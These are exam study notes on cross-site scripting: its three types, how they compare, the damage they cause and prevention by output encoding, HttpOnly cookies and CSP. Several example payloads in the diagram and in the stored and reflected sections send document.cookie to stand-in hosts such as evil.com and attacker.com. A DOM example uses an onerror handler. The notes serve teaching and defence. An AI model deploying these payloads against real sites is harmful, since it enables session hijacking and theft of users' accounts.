# Topic 5: Cross-Site Scripting (XSS) — Working, 3 Types & Prevention

**Module**: Module 4  
**Subject**: Information and Cyber Security (IT-801)  

---

## 1. Simple Definition

> **Cross-Site Scripting (XSS)** is a client-side web application vulnerability in which an attacker injects **malicious client-side scripts (typically JavaScript)** into web pages viewed by other legitimate users.
> - When a victim's browser loads the infected web page, the browser cannot tell that the injected `<script>` came from an attacker rather than the trusted website, so it **executes the script inside the victim's browser session**—allowing the attacker to steal session cookies (`document.cookie`), hijack accounts, deface pages, or log keystrokes.

*(**Exam Note**: Why is it abbreviated **XSS** instead of **CSS**? Because **CSS** is already used for **Cascading Style Sheets** in web development!)*

---

## 2. Block Diagram: How a Cross-Site Scripting (XSS) Attack Works

```
+-------------------+      1. Injects Malicious JS Comment:        +----------------------+
|                   |  `<script>fetch('http://evil.com/steal?c='   |                      |
|     ATTACKER      |   + document.cookie)</script>`               | VULNERABLE WEB SERVER|
|                   | -------------------------------------------> | (Stores or Reflects  |
+-------------------+                                              |  Unescaped Script)   |
          ^                                                        +----------------------+
          |                                                                   |
          | 3. Victim's Browser Executes Script &                             | 2. Sends HTML Page
          |    Sends Victim's Session Cookie to Attacker!                     |    Containing the
          |                                                                   |    Malicious <script>
          |                                                                   v
          |                                                        +----------------------+
          +------------------------------------------------------- |   VICTIM'S BROWSER   |
                     Attacker Hijacks Victim's Session!            | (Trusts Web Server & |
                                                                   |  Runs the JS Code!)  |
                                                                   +----------------------+
```

---

## 3. Three Types of Cross-Site Scripting (XSS)

*(Directly asked in RGPV April 2023 Q.7a & April 2019 Q.8i)*

### Type 1: Stored XSS (Persistent XSS) — *Most Dangerous!*
- **Definition**: In **Stored XSS**, the malicious script injected by the attacker is **permanently saved (persisted)** on the target server (such as inside a SQL database, forum post, product review, comment section, or user profile bio).
- **How It Works**:
  1. Attacker posts a comment on a blog containing:
     ```html
     Great article! <script>new Image().src="http://attacker.com/log?cookie="+document.cookie;</script>
     ```
  2. The web server saves this comment directly into the database without sanitizing HTML tags.
  3. **Every single user** who visits that blog page later receives the stored `<script>` from the server, and their browser automatically executes it!
- **Why It Is Most Dangerous**: Does not require the victim to click any suspicious link; simply viewing a normal page on the website infects thousands of users automatically.

---

### Type 2: Reflected XSS (Non-Persistent XSS) — *Most Common!*
- **Definition**: In **Reflected XSS**, the malicious script is **NOT stored** in the server's database. Instead, it is embedded inside a **crafted URL or HTTP query parameter**, sent to the server, and **immediately "reflected" back** in the server's HTML response (such as a search results page or error message).
- **How It Works**:
  1. Suppose a website search page displays: `You searched for: <search_term>` without escaping HTML.
  2. The attacker crafts a malicious URL and tricks the victim into clicking it (via email or chat):
     ```text
     http://vulnerable-bank.com/search?q=<script>location='http://evil.com/?c='+document.cookie</script>
     ```
  3. When the victim clicks the link, the server echoes the `<script>` back inside the search result HTML page, and the victim's browser executes it.

---

### Type 3: DOM-Based XSS (Document Object Model XSS)
- **Definition**: In **DOM-Based XSS**, the vulnerability exists **entirely in the client-side JavaScript code** running in the browser rather than the server-side PHP/Java/Node.js code. The malicious payload never even has to reach the web server!
- **How It Works**:
  1. Client-side JavaScript reads data from an untrusted **Source** (like `window.location.hash` or `document.URL`) and writes it directly into a dangerous DOM **Sink** (like `element.innerHTML` or `document.write()`).
  2. Example URL:
     ```text
     http://example.com/welcome.html#<img src=x onerror=alert(document.cookie)>
     ```
  3. Everything after `#` is never sent to the server, yet the browser's JavaScript reads `location.hash` and injects it into the DOM, triggering the script!

---

## 4. Comparison Table: Stored XSS vs. Reflected XSS vs. DOM-Based XSS

| Feature | 1. Stored (Persistent) XSS | 2. Reflected (Non-Persistent) XSS | 3. DOM-Based XSS |
| :--- | :--- | :--- | :--- |
| **Where Payload Is Stored** | Permanently saved in the **Server Database**. | Embedded in a **URL / HTTP Request**. | Inside the **URL Fragment (`#`) / Client DOM**. |
| **Where Flaw Exists** | Server-side code (outputs unescaped DB data). | Server-side code (echoes unescaped URL input). | **Client-side JavaScript** (`innerHTML`, `eval`). |
| **Victim Action Needed** | Victim simply visits a legitimate page on the site. | Victim must click a **crafted malicious link**. | Victim must click a **crafted malicious link**. |
| **Scale of Impact** | Affects **all visitors** who view the infected page. | Affects **only the user** who clicked the link. | Affects **only the user** who clicked the link. |
| **Typical Example** | Comment box, user profile, product review. | Search bar `?q=...`, error message page. | Single-Page App reading `location.hash`. |

---

## 5. What Damage Can an Attacker Cause with XSS?

1. **Session Hijacking (Cookie Theft)**: Stealing `document.cookie` to impersonate the victim without knowing their password.
2. **Keylogging & Credential Theft**: Injecting a fake login modal or JavaScript keylogger (`addEventListener('keydown', ...)`) to capture passwords and credit card numbers.
3. **Unauthorized Actions (Forced CSRF)**: Silently forcing the victim's browser to transfer money or change their account email/password.
4. **Website Defacement & Phishing**: Modifying the DOM of the page to display fake news or a fake login form.

---

## 6. How to Prevent Cross-Site Scripting (XSS)

1. **Context-Aware Output Encoding / Escaping (Primary Defense!)**:
   - Before rendering any user-supplied data in HTML, convert special characters into safe HTML entities so the browser treats them as plain text instead of executable code:
     - `<` $\rightarrow$ `&lt;`
     - `>` $\rightarrow$ `&gt;`
     - `"` $\rightarrow$ `&quot;`
     - `'` $\rightarrow$ `&#x27;`
     - `&` $\rightarrow$ `&amp;`
2. **`HttpOnly` Cookie Flag**:
   - Setting `Set-Cookie: session_id=xyz; HttpOnly; Secure` prevents client-side JavaScript (`document.cookie`) from reading the session cookie even if an XSS flaw exists!
3. **Content Security Policy (CSP) HTTP Header**:
   - Sending `Content-Security-Policy: default-src 'self'` blocks inline `<script>` tags and prevents the browser from sending stolen data to external attacker domains.
4. **Use Safe DOM APIs**:
   - Use `element.textContent = userInput` instead of `element.innerHTML = userInput`.